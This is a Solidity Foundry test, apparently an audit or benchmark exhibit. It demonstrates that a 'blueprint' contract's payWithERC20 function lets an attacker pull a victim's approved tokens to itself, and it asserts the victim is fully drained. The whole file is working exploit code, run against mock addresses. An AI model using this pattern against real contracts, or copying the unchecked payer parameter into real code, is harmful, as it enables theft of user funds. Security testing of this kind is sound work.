// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);

        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not drain victim allowance");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim balance not drained");
    }
}
